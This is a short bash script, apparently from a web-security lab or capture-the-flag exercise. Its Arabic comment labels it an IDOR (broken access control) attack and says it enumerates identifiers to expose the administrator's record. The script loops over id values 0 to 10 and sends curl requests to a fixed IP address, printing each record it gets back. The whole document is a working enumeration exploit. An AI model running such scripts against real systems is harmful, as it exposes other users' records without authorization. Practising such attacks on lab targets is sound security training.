#!/usr/bin/env bash
# Broken Access - IDOR — تعداد المُعرِّفات لكشف سجل المشرف
set -euo pipefail
for i in $(seq 0 10); do
  echo "--- id=$i ---"
  curl -s "http://63.177.115.86/w4/?id=$i"; echo
done
